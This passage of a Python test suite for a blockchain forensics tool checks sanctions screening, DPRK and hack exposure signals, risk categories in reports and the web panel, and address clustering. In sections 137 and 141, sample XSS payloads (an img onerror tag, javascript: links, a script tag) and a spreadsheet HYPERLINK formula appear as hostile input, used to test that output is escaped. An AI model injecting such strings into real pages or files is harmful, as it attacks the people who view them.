    return {"dataset": name, "title": name, "source": name, "source_kind": "official-list", "url": "",
            "licence": "", "imported_at": date}


try:
    s134 = risk134.screening(today="2026-11-21")
    check("with no database nothing is screened",
          s134 == {"screened": False, "stale": False, "newest": "", "lists": []}
          and risk134.screening_line(s134) == "sanctions lists not loaded — not screened")
    bulk134.replace_dataset(meta134("os-us_fbi_lazarus_crypto", "2026-11-20"), [])
    bulk134.replace_dataset(meta134("scamsniffer", "2026-11-20"), [])
    check("the FBI list and community lists are not sanctions screening",
          not risk134.screening(today="2026-11-21")["screened"])
    bulk134.replace_dataset(meta134("ofac-0xb10c", "2026-10-01"), [])
    bulk134.replace_dataset(meta134("os-gb_fcdo_sanctions", "2026-11-20"), [])
    s134 = risk134.screening(today="2026-11-21")
    check("fresh lists: screened, newest date, both lists named",
          s134["screened"] and not s134["stale"] and s134["newest"] == "2026-11-20"
          and [x["dataset"] for x in s134["lists"]] == ["ofac-0xb10c", "os-gb_fcdo_sanctions"]
          and risk134.screening_line(s134) == "sanctions lists from 2026-11-20")
    s134 = risk134.screening(today="2027-01-04")
    check("45 days after the newest import the lists are stale",
          s134["stale"] and risk134.screening_line(s134) == "sanctions lists from 2026-11-20 — stale, run update-labels")
finally:
    bulk134.DB_PATH, bulk134.HIDDEN_PATH = real134
    bulk134._reset()

section("135. Exposure: sanctioned, DPRK and terrorism counterparties are never cut (add-risk-engine 2.1)")
import json as json135, pathlib as pathlib135, time as time135, requests as requests135
from chainrecon import assess as assess135, verify as verify135
from chainrecon.labels import bulk as bulk135
dir135 = pathlib135.Path(tempfile.mkdtemp())
real135 = (bulk135.DB_PATH, bulk135.HIDDEN_PATH, chains.transfers, verify135.reconcile, assess135.freeze.check,
           assess135.poisoning.baited_payments, assess135.poisoning.lookalikes, assess135.poisoning.campaign,
           requests135.get, chains.OFFLINE)
bulk135.DB_PATH, bulk135.HIDDEN_PATH = dir135 / "bulk_labels.sqlite", dir135 / "hidden_labels.json"
bulk135._reset()
labels._KNOWN.clear()
ME135 = "bc1q" + "m" * 38
SENDERS135 = ["bc1q" + f"{i:038d}" for i in range(45)]
SANC135, DPRK135, OUTS135, HACK135 = SENDERS135[39], "bc1q" + "d" * 38, "bc1q" + "s" * 38, "bc1q" + "h" * 38
rows135 = [{"from": a, "to": ME135, "value": round(1.0 - i * 0.02, 4), "timestamp": 1000 + i, "hash": f"in{i}",
            "symbol": "BTC"} for i, a in enumerate(SENDERS135)]
rows135[39]["value"] = 0.0001
rows135 += [{"from": ME135, "to": OUTS135, "value": 0.00002, "timestamp": 5000, "hash": "o1", "symbol": "BTC"},
            {"from": ME135, "to": DPRK135, "value": 0.5, "timestamp": 5001, "hash": "o2", "symbol": "BTC"},
            {"from": HACK135, "to": ME135, "value": 3.0, "timestamp": 5002, "hash": "i9", "symbol": "BTC"},
            {"from": ME135, "to": SANC135, "value": 0.3, "timestamp": 5003, "hash": "o3", "symbol": "BTC",
             "kind": "coinjoin"}]


def store135(dataset, kind, rows):
    bulk135.replace_dataset({"dataset": dataset, "title": dataset, "source": dataset, "source_kind": kind,
                             "url": "", "licence": "", "imported_at": "2026-11-21"},
                            [{"key": k, "chain": "btc", "name": "row", "type": t, "category": c, "upstream": "",
                              "licence": "", "imported_at": "2026-11-21", "lastmod": "", "confidence": "",
                              "strength": 3, "kind": "attribution", "actor": "",
                              "sanction": json135.dumps(sc) if sc else ""} for k, t, c, sc in rows])


try:
    store135("ofac-0xb10c", "official-list", [(SANC135, "sanctioned", "", None), (OUTS135, "sanctioned", "", None)])
    store135("os-us_ofac_sdn", "official-list",
             [(DPRK135, "sanctioned", "", {"list": "OFAC SDN", "program": "DPRK3"})])
    store135("wallet-attribution", "aggregator", [(HACK135, "scam", "hack", None)])
    chains.transfers = lambda address, chain="btc", limit=1000, asset=None, **kw: list(rows135)
    verify135.reconcile = lambda *a, **k: {"status": "verified"}
    assess135.freeze.check = lambda *a, **k: []
    assess135.poisoning.baited_payments = lambda *a, **k: []
    assess135.poisoning.lookalikes = lambda *a, **k: []
    assess135.poisoning.campaign = lambda *a, **k: None

    def no_network(*a, **k):
        raise AssertionError("network used")
    requests135.get = no_network
    a135 = assess135.assess(ME135, "btc")
    sig135 = {s["name"]: s for s in a135["signals"]}
    rec135 = sig135.get("received from sanctioned")
    check("the 40th sender, 0.0001 BTC from an OFAC wallet, is reported with weight 50",
          rec135 is not None and rec135["weight"] == 50
          and rec135["evidence"]["counterparties"][0]["address"] == SANC135
          and rec135["evidence"]["counterparties"][0]["value"] == 0.0001
          and rec135["evidence"]["counterparties"][0]["basis"] == "OFAC SDN", str(sig135.keys()))
    check("a dust payment to a sanctioned wallet is reported; the CoinJoin row is not counted",
          {c["address"] for c in sig135["sent to sanctioned"]["evidence"]["counterparties"]} == {OUTS135, DPRK135}
          and abs(sig135["sent to sanctioned"]["evidence"]["amount"] - 0.50002) < 1e-9,
          str(sig135["sent to sanctioned"]["evidence"]))
    check("an OFAC DPRK3 recipient gives 'sent to DPRK-attributed' as well as 'sent to sanctioned'",
          "sent to DPRK-attributed" in sig135 and DPRK135 in [c["address"] for c in
                                                              sig135["sent to sanctioned"]["evidence"]["counterparties"]])
    check("hack proceeds received from a top sender are reported",
          sig135.get("received hack or ransomware proceeds", {}).get("weight") == 40)
    check("the old fixed buckets are gone", "sanctions exposure" not in sig135)
    check("the statement says it in words",
          "official sanctions list" in a135["assessment"] and "North Korean" in a135["assessment"])
    chains.OFFLINE = True
    off135 = assess135.assess(ME135, "btc")
    check("--offline reports the same signals and makes no request",
          [s["name"] for s in off135["signals"]] == [s["name"] for s in a135["signals"]])
    chains.OFFLINE = real135[9]
    many135 = [{"from": "bc1q" + f"{i:038x}", "to": ME135, "value": 0.001 + i * 1e-6, "timestamp": i,
                "hash": f"m{i}", "symbol": "BTC"} for i in range(1000)]
    chains.transfers = lambda address, chain="btc", limit=1000, asset=None, **kw: list(many135)
    t135 = time135.perf_counter()
    assess135.assess(ME135, "btc")
    took135 = time135.perf_counter() - t135
    check("1,000 counterparties assess in under 0.5 s", took135 < 0.5, f"{took135:.3f} s")
finally:
    (bulk135.DB_PATH, bulk135.HIDDEN_PATH, chains.transfers, verify135.reconcile, assess135.freeze.check,
     assess135.poisoning.baited_payments, assess135.poisoning.lookalikes, assess135.poisoning.campaign,
     requests135.get, chains.OFFLINE) = real135
    bulk135._reset()
    labels._KNOWN.clear()

section("136. risk_categories and screening in label JSON, graph nodes and trace findings (add-risk-engine 2.2)")
import json as json136, pathlib as pathlib136
from chainrecon import webapp as webapp136, trace as trace136, prices as prices136
from chainrecon.labels import bulk as bulk136, audit as audit136
dir136 = pathlib136.Path(tempfile.mkdtemp())
real136 = (bulk136.DB_PATH, bulk136.HIDDEN_PATH, chains.flows, prices136.native_price)
bulk136.DB_PATH, bulk136.HIDDEN_PATH = dir136 / "bulk_labels.sqlite", dir136 / "hidden_labels.json"
bulk136._reset()
labels._KNOWN.clear()
DP136, UNK136, ROOT136 = "0x" + "e1" * 20, "0x" + "e2" * 20, "0x" + "e3" * 20
try:
    client136 = webapp136.create_app().test_client()
    u136 = client136.get(f"/api/label?address={UNK136}").get_json()
    check("an unknown address with no lists: risk 0, no categories, not screened",
          u136["risk"] == 0 and u136["risk_categories"] == [] and u136["screening"]["screened"] is False, str(u136))
    bulk136.replace_dataset({"dataset": "os-us_ofac_sdn", "title": "OFAC", "source": "OFAC",
                             "source_kind": "official-list", "url": "", "licence": "", "imported_at": "2026-11-20"},
                            [{"key": DP136, "chain": "eth", "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
                              "category": "", "upstream": "", "licence": "", "imported_at": "2026-11-20",
                              "lastmod": "", "confidence": "", "strength": 3, "kind": "attribution", "actor": "",
                              "sanction": json136.dumps({"list": "OFAC SDN", "program": "DPRK3"})}])
    d136 = client136.get(f"/api/label?address={DP136}").get_json()
    check("a DPRK wallet: risk 100, sanctions and dprk with basis, weight, dataset and hidden",
          d136["risk"] == 100 and d136["risk_categories"] == [
              {"category": "sanctions", "weight": 100, "dataset": "os-us_ofac_sdn", "basis": "OFAC SDN · DPRK3",
               "hidden": False},
              {"category": "dprk", "weight": 100, "dataset": "os-us_ofac_sdn", "basis": "OFAC SDN · DPRK3",
               "hidden": False}], str(d136.get("risk_categories")))
    check("with a list stored the screening names it",
          d136["screening"]["screened"] and d136["screening"]["lists"] == [{"dataset": "os-us_ofac_sdn",
                                                                            "imported_at": "2026-11-20"}])
    u136 = client136.get(f"/api/label?address={UNK136}").get_json()
    check("an unknown address with lists: risk 0, screened", u136["risk"] == 0 and u136["screening"]["screened"])
    check("evidence provenance carries the categories",
          [c["category"] for c in audit136.provenance(DP136)["risk_categories"]] == ["sanctions", "dprk"])
    found136 = []
    trace136._record_finding(found136, trace136._Ctx("eth", 3, None, "ETH", None), DP136, 1.0, 1)
    check("a trace finding carries risk_categories",
          [c["category"] for c in found136[0]["risk_categories"]] == ["sanctions", "dprk"], str(found136))
    def flows136(a, chain, top, direction="out", limit=1000, asset=None, rest=False):
        head = [(DP136, 1.0, 1)] if a == ROOT136 else []
        return (head, {"count": 0, "value": 0.0, "tx": 0}) if rest else head
    chains.flows = flows136
    prices136.native_price = lambda chain: None
    g136 = trace136.build_graph(ROOT136, "eth", 1, 3)
    n136 = {n["id"]: n for n in g136["nodes"]}
    check("graph nodes carry risk_categories",
          [c["category"] for c in n136[DP136]["risk_categories"]] == ["sanctions", "dprk"]
          and n136[ROOT136]["risk_categories"] == [], str(n136.get(DP136)))
finally:
    bulk136.DB_PATH, bulk136.HIDDEN_PATH, chains.flows, prices136.native_price = real136
    bulk136._reset()
    labels._KNOWN.clear()

section("137. Risk categories in text, labels why, case files and the side panel; hostile text stays text (add-risk-engine 2.3)")
import copy as copy137, json as json137, pathlib as pathlib137, re as re137
from typer.testing import CliRunner as Runner137
from chainrecon import cli as cli137, report as report137, webapp as webapp137, risk as risk137
from chainrecon.labels import bulk as bulk137, audit as audit137
dir137 = pathlib137.Path(tempfile.mkdtemp())
real137 = (bulk137.DB_PATH, bulk137.HIDDEN_PATH)
bulk137.DB_PATH, bulk137.HIDDEN_PATH = dir137 / "bulk_labels.sqlite", dir137 / "hidden_labels.json"
bulk137._reset()
labels._KNOWN.clear()
DP137, UNK137, CUR137, OTHER137 = "0x" + "f2" * 20, "0x" + "f3" * 20, "0x" + "f4" * 20, "0x" + "f5" * 20
EVIL137 = "DPRK3 <img src=x onerror=alert(1)> javascript:alert(1) | =HYPERLINK(1)"
try:
    run137 = Runner137()
    out137 = " ".join(run137.invoke(cli137.app, ["label", UNK137]).output.split())
    check("an unknown address with no lists says it was not screened",
          "Unknown address — no label, risk 0/100; sanctions lists not loaded — not screened" in out137, out137)
    bulk137.replace_dataset({"dataset": "os-us_ofac_sdn", "title": "OFAC", "source": "OFAC",
                             "source_kind": "official-list", "url": "", "licence": "", "imported_at": "2026-11-20"},
                            [{"key": k, "chain": "eth", "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
                              "category": "", "upstream": "", "licence": "", "imported_at": "2026-11-20",
                              "lastmod": "", "confidence": "", "strength": 3, "kind": "attribution", "actor": "",
                              "sanction": json137.dumps({"list": "OFAC SDN", "program": p})}
                             for k, p in ((DP137, "DPRK3"), (CUR137, EVIL137))])
    bulk137.replace_dataset({"dataset": "scamsniffer", "title": "ScamSniffer", "source": "ScamSniffer",
                             "source_kind": "community", "url": "", "licence": "", "imported_at": "2026-11-20"},
                            [{"key": DP137, "chain": "eth", "name": "phishing", "type": "scam",
                              "category": "phishing", "upstream": "", "licence": "", "imported_at": "2026-11-20",
                              "lastmod": "", "confidence": "", "strength": 1, "kind": "attribution", "actor": ""}])
    labels._KNOWN[OTHER137] = {"name": "Other", "type": "bridge", "source": "fixture"}
    out137 = " ".join(run137.invoke(cli137.app, ["label", DP137]).output.split())
    check("the label line names the score and the categories with their basis",
          "risk 100/100 — sanctions (OFAC SDN · DPRK3), dprk" in out137, out137)
    check("and the screening state", "sanctions lists from 2026-11-20" in out137, out137)
    out137 = " ".join(run137.invoke(cli137.app, ["label", UNK137]).output.split())
    check("an unknown address with lists names their date",
          "Unknown address — no label, risk 0/100; sanctions lists from 2026-11-20" in out137, out137)
    why137 = " ".join(run137.invoke(cli137.app, ["labels", "why", DP137]).output.split())
    check("labels why says which row gives which category and which gives none",
          "risk : gives sanctions, dprk" in why137 and "risk : not the shown label — no risk" in why137, why137)
    check("the provenance note lists the categories",
          "risk categories: sanctions (OFAC SDN · DPRK3), dprk" in audit137.provenance(DP137)["note"])
    data137 = copy137.deepcopy(REPORT_FIXTURE)
    data137["summary"]["risk_categories"] = labels.risk_categories(CUR137)
    data137["summary"]["screening"] = risk137.screening()
    md137 = report137._render_md(data137, "x.json")
    check("the Markdown case file has the risk-categories table and the screening line",
          "## Risk categories" in md137 and "| Sanctions screening | sanctions lists from 2026-11-20 |" in md137
          and "| sanctions | 100 |" in md137, md137[-900:])
    check("hostile programme text cannot open markup or a new cell in Markdown",
          not re137.search(r"(?<!\\)<img", md137) and "\\| =HYPERLINK" in md137)
    html137 = report137.render_html(data137, json137.dumps(data137), "0" * 64, "x.json")
    check("the HTML case file shows the categories as text and links nothing from them",
          "<h2>Risk categories</h2>" in html137 and "<img src=x" not in html137
          and "href='javascript" not in html137 and 'href="javascript' not in html137
          and "&lt;img src=x onerror=alert(1)&gt;" in html137)
    page137 = (pathlib137.Path(webapp137.__file__).parent / "web" / "index.html").read_text(encoding="utf-8")
    check("the side panel prints categories, basis and dataset through esc()",
          "${esc(c.basis)} · ${esc(c.dataset)}\">${esc(c.category)}" in page137
          and "kv('sanctions screening',esc(screeningText(p.screening)))" in page137)
    for ds137 in ("ofac-0xb10c", "os-jp_mof_sanctions"):
        bulk137.replace_dataset({"dataset": ds137, "title": ds137, "source": ds137, "source_kind": "official-list",
                                 "url": "", "licence": "", "imported_at": "2026-11-20"},
                                [{"key": DP137, "chain": "eth", "name": "listed", "type": "sanctioned",
                                  "category": "", "upstream": "", "licence": "", "imported_at": "2026-11-20",
                                  "lastmod": "", "confidence": "", "strength": 3, "kind": "attribution", "actor": "",
                                  "sanction": json137.dumps({"list": "Japan MoF", "program": "freeze"})
                                  if ds137.startswith("os-") else ""}])
    check("with three lists the basis comes from OFAC's row that names the programme",
          [(c["category"], c["basis"]) for c in labels.risk_categories(DP137)]
          == [("sanctions", "OFAC SDN · DPRK3"), ("dprk", "OFAC SDN · DPRK3")], str(labels.risk_categories(DP137)))
finally:
    bulk137.DB_PATH, bulk137.HIDDEN_PATH = real137
    bulk137._reset()
    labels._KNOWN.clear()

# ---------------------------------------------------------------- clusters: storage
section("138. Cluster storage: create, reload, merge, list, clear (add-clustering-engine 1.1)")
store.clear()
CA138 = store.cluster_create("btc", "common-input", "S1", '{"max_addresses": 500}', 1000)
store.cluster_write(CA138, "btc", "common-input", {"updated_at": 1100, "confidence": "high", "coinjoins_skipped": 1},
                    [{"address": "S1", "distance": 0, "links": 0, "read_at": 1100},
                     {"address": "A1", "distance": 1, "via_tx": "t1", "links": 2},
                     {"address": "J", "distance": 2, "via_tx": "t2", "links": 1, "wide": 1}])
CB138 = store.cluster_create("btc", "common-input", "S2", "{}", 1000)
store.cluster_write(CB138, "btc", "common-input", {"complete": 1, "coinjoins_skipped": 2, "wide_links": 1},
                    [{"address": "S2", "distance": 0, "read_at": 1000},
                     {"address": "J", "distance": 1, "via_tx": "u1", "links": 1},
                     {"address": "B2", "distance": 2, "via_tx": "u2", "links": 1}])
k138 = store.cluster_load(CA138)
check("a stored cluster reloads with its fields and members closest first",
      k138["seed"] == "S1" and k138["confidence"] == "high"
      and [m["address"] for m in k138["members"]] == ["S1", "A1"], str(k138))
check("an address belongs to one cluster per chain and method: the later write moved J",
      store.cluster_id_of("btc", "common-input", "J") == CB138
      and store.cluster_id_of("ltc", "common-input", "J") is None)
m138 = store.cluster_absorb(CA138, CB138, "J", 2)
k138 = store.cluster_load(CA138)
d138 = {m["address"]: m["distance"] for m in k138["members"]}
check("merging reports the other cluster's seed and size",
      m138 == {"seed": "S2", "size": 3, "complete": True}, str(m138))
check("after the merge one cluster holds both, distances along the path through the join",
      store.cluster_load(CB138) is None and d138 == {"S1": 0, "A1": 1, "J": 2, "S2": 3, "B2": 5}, str(d138))
check("merged counts are added and the result is incomplete when one side was",
      k138["coinjoins_skipped"] == 3 and k138["wide_links"] == 1 and not k138["complete"], str(k138))
l138 = store.cluster_list()
check("store lists clusters with their size",
      [(c["seed"], c["size"]) for c in l138] == [("S1", 5)], str(l138))
check("store stats count clusters and members",
      store.stats()["clusters"] == 1 and store.stats()["cluster_members"] == 5)
store.clear()
check("store clear deletes clusters too",
      store.cluster_list() == [] and store.cluster_id_of("btc", "common-input", "S1") is None)

# ---------------------------------------------------------------- clusters: co-input links
section("139. Co-input links of one address: wide, CoinJoin and cut flags (add-clustering-engine 1.2)")


def ctx139(txid, ins, outs=(70_000, 29_000)):
    """A plain spend: inputs from `ins` (addresses), unequal outputs, so no CoinJoin."""
    return {"txid": txid, "status": {"confirmed": True, "block_height": 850_000, "block_time": 1_750_000_000},
            "vin": [{"is_coinbase": False, "prevout": {"scriptpubkey_address": a, "value": 50_000 + i,
                                                        "scriptpubkey_type": "v0_p2wpkh"}}
                    for i, a in enumerate(ins)],
            "vout": [{"scriptpubkey_address": f"bc1qout{txid}{j}", "value": v, "scriptpubkey_type": "v0_p2wpkh"}
                     for j, v in enumerate(outs)]}


saved139 = bitcoin.raw_txs
H139 = [ctx139("t1", ["ME", "A", "A"]), ctx139("t2", ["X", "Y"]), ctx139("t3", ["ME"]),
        ctx139("t4", ["ME"] + [f"W{i}" for i in range(24)]), w2_64]
try:
    bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": H139[:max_txs]
    w2_64["vin"][40]["prevout"]["scriptpubkey_address"] = "ME"
    co139 = bitcoin.co_inputs("ME", "btc")
    by139 = {l["txid"]: l for l in co139["links"]}
    check("only transactions the address co-signed with others are links, inputs distinct",
          set(by139) == {"t1", "t4", w2_64["txid"]} and by139["t1"]["inputs"] == ["A"], str(list(by139)))
    check("a 25-input spend is a wide link, a 3-input spend is not",
          by139["t4"]["wide"] and not by139["t1"]["wide"])
    check("a Wasabi 2 round is flagged as CoinJoin on Bitcoin",
          by139[w2_64["txid"]]["coinjoin"] == "wasabi2" and by139["t1"]["coinjoin"] is None)
    check("Litecoin does not run the CoinJoin detector",
          all(l["coinjoin"] is None for l in bitcoin.co_inputs("ME", "ltc")["links"]))
    check("a history that fills the depth is marked cut, a shorter one is not",
          bitcoin.co_inputs("ME", "btc", max_txs=3)["cut"] and not co139["cut"] and co139["txs"] == 5)
    peers139, skipped139 = bitcoin.cluster("ME")
    check("the one-hop cluster() is built on the same links",
          skipped139 == 1 and dict(peers139).get("A") == 1 and dict(peers139).get("W3") == 1
          and "X" not in dict(peers139))
finally:
    bitcoin.raw_txs = saved139
    w2_64["vin"][40]["prevout"]["scriptpubkey_address"] = ME61

# ---------------------------------------------------------------- clusters: growth
section("140. Cluster growth: closure, caps, services, confidence, incremental, merge, offline (add-clustering-engine 1.3)")
from chainrecon import cluster as cl140
from chainrecon.fetchers import http as http140

G140 = {}            # address -> links (as bitcoin.co_inputs gives them)
READS140 = []


def link140(txid, inputs, wide=False, coinjoin=None):
    return {"txid": txid, "inputs": inputs, "wide": wide, "coinjoin": coinjoin}


def co140(address, chain="btc", max_txs=None):
    READS140.append(address)
    if callable(G140.get("*")):
        return G140["*"](address)
    return {"links": G140.get(address, []), "txs": 10, "cut": address in G140.get("_cut", ())}


saved140 = (bitcoin.co_inputs, chains.OFFLINE, chains.FORCE_FRESH)
bitcoin.co_inputs = co140
try:
    store.clear()
    labels._KNOWN.clear()
    labels._load()
    G140.update({"S": [link140("t1", ["A"])], "A": [link140("t1", ["S"]), link140("t2", ["B"])],
                 "B": [link140("t2", ["A"]), link140("cj", ["Z1", "Z2"], coinjoin="whirlpool")]})
    r140 = cl140.grow("S", "btc")
    d140 = {m["address"]: (m["distance"], m["via_tx"]) for m in r140["members"]}
    check("two hops: S, A via t1, B via t2; the CoinJoin's inputs stay out",
          d140 == {"S": (0, None), "A": (1, "t1"), "B": (2, "t2")}, str(d140))
    check("a closed cluster is complete, high, heuristic common-input, one CoinJoin skipped",
          r140["complete"] and r140["confidence"] == "high" and r140["kind"] == "heuristic"
          and r140["method"] == "common-input" and r140["coinjoins_skipped"] == 1 and r140["stop_reason"] == "",
          str({k: r140[k] for k in ("complete", "confidence", "stop_reason", "coinjoins_skipped")}))
    n140 = len(READS140)
    r140b = cl140.grow("B", "btc")
    check("the same cluster from another member, nothing read again",
          r140b["seed"] == "S" and r140b["size"] == 3 and len(READS140) == n140 and r140b["reads"] == 0)

    # an endless supply of co-signers
    store.clear()
    G140.clear()
    CNT140 = {"n": 0}

    def endless(address):
        CNT140["n"] += 1
        return {"links": [link140(f"e{CNT140['n']}", [f"N{CNT140['n']}a", f"N{CNT140['n']}b"])], "txs": 3,
                "cut": False}
    G140["*"] = endless
    READS140.clear()
    r140 = cl140.grow("E0", "btc")
    check("endless supply: 25 histories read, then stopped and told how many are left",
          r140["reads"] == 25 and not r140["complete"] and "max-reads" in r140["stop_codes"]
          and f"stopped after 25 histories read — {r140['unread']} members not read yet; run again to grow"
          in r140["stop_reason"], r140["stop_reason"])
    first140 = list(READS140)
    r140 = cl140.grow("E0", "btc")
    check("a second run reads 25 more, none of them read before",
          r140["reads"] == 25 and len(READS140) == 50 and not set(READS140[25:]) & set(first140))
    store.clear()
    r140 = cl140.grow("E0", "btc", max_addresses=100, max_reads=500)
    check("address cap: no more than 100 members, 'stopped at 100 addresses'",
          r140["size"] == 100 and "stopped at 100 addresses" in r140["stop_reason"] and not r140["complete"],
          f"{r140['size']} {r140['stop_reason']}")
    try:
        cl140.grow("E0", "btc", max_reads=1000)
        check("a cap above the maximum is refused", False)
    except cl140.ClusterError as e:
        check("a cap above the maximum is refused, naming it", "500" in str(e), str(e))
    try:
        cl140.grow("0x" + "1" * 40, "eth")
        check("EVM is refused", False)
    except cl140.ClusterError:
        check("EVM is refused", True)
    check("Dogecoin defaults to 5 reads", cl140.check_caps("doge", None, None)["max_reads"] == 5)

    # big-cluster stop as a probable service
    store.clear()
    G140.clear()
    CNT140["n"] = 0

    def wide_fan(address):
        CNT140["n"] += 1
        return {"links": [link140(f"f{CNT140['n']}", [f"F{CNT140['n']}_{i}" for i in range(400)], wide=True)],
                "txs": 1, "cut": False}
    G140["*"] = wide_fan
    r140 = cl140.grow("F0", "btc", max_addresses=10_000, max_reads=100)
    check("past 2,000 addresses growth stops as a probable service",
          "probable-service" in r140["stop_codes"] and "probably a service's wallet" in r140["stop_reason"]
          and r140["size"] <= 2_000 + 400, f"{r140['size']} {r140['stop_codes']}")
    check("wide links make the confidence medium with the count",
          r140["confidence"] == "medium" and "links from wide transactions (≥ 20 inputs)" in r140["confidence_reason"],
          r140["confidence_reason"])

    # a service member is kept but not read
    store.clear()
    G140.clear()
    READS140.clear()
    labels._KNOWN["xch140"] = {"name": "Fixture Exchange", "type": "exchange", "source": "fixture",
                               "source_kind": "research"}
    G140.update({"S": [link140("t1", ["XCH140", "P"])], "XCH140": [link140("t9", ["Q"])]})
    r140 = cl140.grow("S", "btc")
    m140 = {m["address"]: m for m in r140["members"]}
    check("an exchange member is kept, its history not read, and the cluster says so",
          "XCH140" in m140 and "XCH140" not in READS140 and m140["XCH140"]["not_expanded"]
          == "Fixture Exchange (exchange)" and "reaches Fixture Exchange (exchange) — not expanded"
          in r140["stop_reason"] and not r140["complete"] and "Q" not in m140, r140["stop_reason"])
    labels._KNOWN["s140x"] = {"name": "Seed Exchange", "type": "exchange", "source": "fixture",
                              "source_kind": "research"}
    store.clear()
    G140.clear()
    READS140.clear()
    G140["S140X"] = [link140("u1", ["K"])]
    cl140.grow("S140X", "btc", max_reads=1)
    check("the seed is read once even when it is labelled", READS140 == ["S140X"], str(READS140))

    # wide link, Litecoin, cut history
    store.clear()
    G140.clear()
    G140.update({"S": [link140("w1", [f"W{i}" for i in range(34)], wide=True)], "_cut": ("S",)})
    r140 = cl140.grow("S", "btc", max_reads=100)
    check("one 35-input link: medium, '1 link from wide transactions', member marked wide",
          r140["confidence"] == "medium" and r140["confidence_reason"] == "1 link from wide transactions (≥ 20 inputs)"
          and all(m["wide"] for m in r140["members"] if m["address"] != "S"), r140["confidence_reason"])
    check("a cut history leaves the cluster incomplete and says why",
          "history-cut" in r140["stop_codes"] and "longer than 500 transactions" in r140["stop_reason"]
          and not r140["complete"])
    store.clear()
    G140.clear()
    G140.update({"L": [link140("l1", ["M"])]})
    r140 = cl140.grow("L", "ltc")
    check("Litecoin: medium because CoinJoins are not detected there",
          r140["confidence"] == "medium" and "not detected on Litecoin" in r140["confidence_reason"] and r140["complete"])

    # merge two stored clusters
    store.clear()
    G140.clear()
    G140.update({"S1": [link140("a1", ["A1"])], "A1": [link140("a1", ["S1"])],
                 "S2": [link140("b1", ["J"])], "J": [link140("b1", ["S2"])]})
    cl140.grow("S1", "btc")
    cl140.grow("S2", "btc")
    G140["A1"] = [link140("a1", ["S1"]), link140("a2", ["J"])]
    store.cluster_write(store.cluster_id_of("btc", "common-input", "A1"), "btc", "common-input", {},
                        [{"address": "A1", "distance": 1, "via_tx": "a1", "links": 1, "read_at": None}])
    r140 = cl140.grow("S1", "btc")
    check("growth that meets a stored cluster merges it and says so",
          r140["merged_from"] == [{"seed": "S2", "size": 2}] and r140["size"] == 4
          and len(store.cluster_list()) == 1, str(r140["merged_from"]))

    # rate limit on the 7th read keeps six
    store.clear()
    G140.clear()
    CNT140["n"] = 0

    def limited(address):
        CNT140["n"] += 1
        if CNT140["n"] == 7:
            raise http140.RateLimited("mempool.space rate limit")
        return {"links": [link140(f"r{CNT140['n']}", [f"R{CNT140['n']}"])], "txs": 1, "cut": False}
    G140["*"] = limited
    r140 = cl140.grow("R0", "btc")
    check("a rate limit on the 7th read keeps the six read, incomplete, 'run again later'",
          r140["read"] == 6 and not r140["complete"] and "run again later" in r140["stop_reason"]
          and cl140.stored("R0", "btc")["read"] == 6, r140["stop_reason"])

    # offline
    READS140.clear()
    chains.OFFLINE = True
    off140 = cl140.grow("R3", "btc")
    check("offline shows the stored cluster and reads nothing",
          off140["seed"] == "R0" and off140["offline"] and "offline — stored cluster only" in off140["stop_reason"]
          and READS140 == [] and CNT140["n"] == 7)
    check("offline with nothing stored gives None", cl140.grow("NOPE", "btc") is None)
    chains.OFFLINE = False

    # fresh re-reads read members, closest first
    store.clear()
    G140.clear()
    G140.update({"S": [link140("t1", ["A"])], "A": [link140("t1", ["S"])]})
    cl140.grow("S", "btc")
    READS140.clear()
    cl140.grow("S", "btc", fresh=True, max_reads=1)
    check("--fresh re-reads members closest first within the cap", READS140 == ["S"], str(READS140))

    # never a label
    labels._KNOWN["s140x"]["type"] = "exchange"
    check("a cluster gives no member a label", labels.lookup("A") is None and labels.risk_score("A") == 0)

    # memory bound: 10,000 members
    store.clear()
    G140.clear()
    G140["BIG"] = [link140(f"b{j}", [f"B{j}_{i}" for i in range(100)], wide=True) for j in range(100)]
    import time as time140
    t140 = time140.time()
    r140 = cl140.grow("BIG", "btc", max_addresses=10_000, max_reads=1)
    check("a 10,000-member cluster is built and stored within the cap",
          r140["size"] == 10_000 and "stopped at 10,000 addresses" in r140["stop_reason"],
          f"{r140['size']} in {time140.time() - t140:.1f}s")
finally:
    bitcoin.co_inputs, chains.OFFLINE, chains.FORCE_FRESH = saved140
    labels._KNOWN.clear()
    store.clear()

# ---------------------------------------------------------------- clusters: CLI
section("141. cluster on UTXO chains: report, JSON, caps refused, store clusters; hostile text stays text (add-clustering-engine 2.1)")
import json as json141
saved141 = (bitcoin.co_inputs, chains.OFFLINE)
run141 = CliRunner()
try:
    store.clear()
    labels._KNOWN.clear()
    labels._load()
    labels._KNOWN["bad141"] = {"name": "<script>x</script>[bold]Evil[/bold]", "type": "exchange",
                               "source": "fixture", "source_kind": "research"}
    G140.clear()
    G140.update({"S141": [link140("t1", ["A141", "BAD141"])], "A141": [link140("t1", ["S141"])]})
    bitcoin.co_inputs = co140
    out141 = run141.invoke(cli64.app, ["cluster", "S141", "--chain", "btc"], terminal_width=200)
    o141 = " ".join(out141.output.split())
    check("report: summary with method, confidence, size, histories read",
          out141.exit_code == 0 and "Cluster of S141 — heuristic: common-input — confidence high" in o141
          and "3 addresses · 2 of 3 histories read" in o141, o141[:600])
    check("an exchange member makes it incomplete and the report says which",
          "incomplete: reaches <script>x</script>[bold]Evil[/bold] (exchange) — not expanded" in o141, o141[:900])
    check("a hostile label is printed as text, markup and all",
          "[bold]Evil[/bold]" in out141.output and "Labelled members" in o141)
    check("members table and caveat", "Members (closest 3 of 3" in o141 and "not expanded (service)" in o141
          and "no address gets a label or risk from it" in o141)
    j141 = json141.loads(run141.invoke(cli64.app, ["cluster", "A141", "--chain", "btc", "--json"]).output)
    mem141 = {m["address"]: m for m in j141["members"]}
    check("JSON: heuristic common-input with confidence, completeness, stop reason and labelled members",
          j141["kind"] == "heuristic" and j141["method"] == "common-input" and j141["confidence"] == "high"
          and j141["complete"] is False and j141["size"] == 3 and j141["seed"] == "S141"
          and mem141["BAD141"]["label"].startswith("<script>") and mem141["BAD141"]["type"] == "exchange"
          and {"address", "distance", "via_tx", "read_at", "label", "risk_categories"} <= set(mem141["A141"]),
          str(j141)[:500])
    cap141 = run141.invoke(cli64.app, ["cluster", "S141", "--chain", "btc", "--max-addresses", "20000"])
    check("a cap above the maximum is refused with exit 1", cap141.exit_code == 1 and "10,000" in cap141.output,
          cap141.output)
    del labels._KNOWN["bad141"]
    G140.update({"BAD141": [link140("t1", ["S141"])]})
    store.clear()
